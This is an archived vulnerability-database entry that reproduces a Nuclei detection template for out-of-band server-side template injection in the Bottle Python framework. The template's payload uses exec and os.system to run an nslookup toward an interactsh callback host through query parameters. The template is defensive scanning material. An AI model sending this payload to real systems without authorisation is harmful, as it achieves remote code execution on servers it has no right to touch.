---
title: 'bottle-oob: Bottle - Out of Band Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Bottle
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/bottle-oob.yaml
biupoc_url: https://poc.biu.life/ti/ZSs411CgRklq7pWw4styzyrQjbFMk1HNGRgsPpFXbg--EC7-yETHKCiJRqp8j60A1n0mWDLLQq9hzaMaw9pj7m8v-G1EC5M
references:
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://s4e.io/tools/bottle-out-of-band-template-injection-ssti-scanner
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/ssti/oob
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md
---

# bottle-oob: Bottle - Out of Band Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZSs411CgRklq7pWw4styzyrQjbFMk1HNGRgsPpFXbg--EC7-yETHKCiJRqp8j60A1n0mWDLLQq9hzaMaw9pj7m8v-G1EC5M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Bottle
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: bottle-oob

info:
  name: Bottle - Out of Band Template Injection
  author: 0xAwali,DhiyaneshDK
  severity: high
  reference:
    - https://bottlepy.org/docs/dev/
    - https://medium.com/@0xAwali/template-engines-injection-101-4f2fe59e5756
  metadata:
    verified: true
  tags: ssti,dast,oast,oob,vuln

variables:
  oast: "{{interactsh-url}}"

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "{{exec('import+os')}}{{exec('os.system(\"nslookup+-type=SRV+{{interactsh-url}}\")')}}"

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    skip-variables-check: true

    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and
# digest: 4b0a00483046022100a92ae4fac72f544f364bda53a299b0c8ec0f100e7214207ec18cdac184fd8883022100c6ee6753b6c703415440b9f56c5b2bba10498fac41d10dfafa28c0dd1757104d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_bottle-oob-bottle-out-of-band-template-injection.yaml`](../../pocs/2025/2025_bottle-oob-bottle-out-of-band-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/bottle-oob.yaml
- https://projectdiscovery.io/blog/crafting-dast-nuclei-templates-for-oob-template-engines-injection-a-practical-guide
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.1
- https://s4e.io/tools/bottle-out-of-band-template-injection-ssti-scanner
- https://github.com/projectdiscovery/nuclei-templates/tree/main/dast/vulnerabilities/ssti/oob
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/README.md
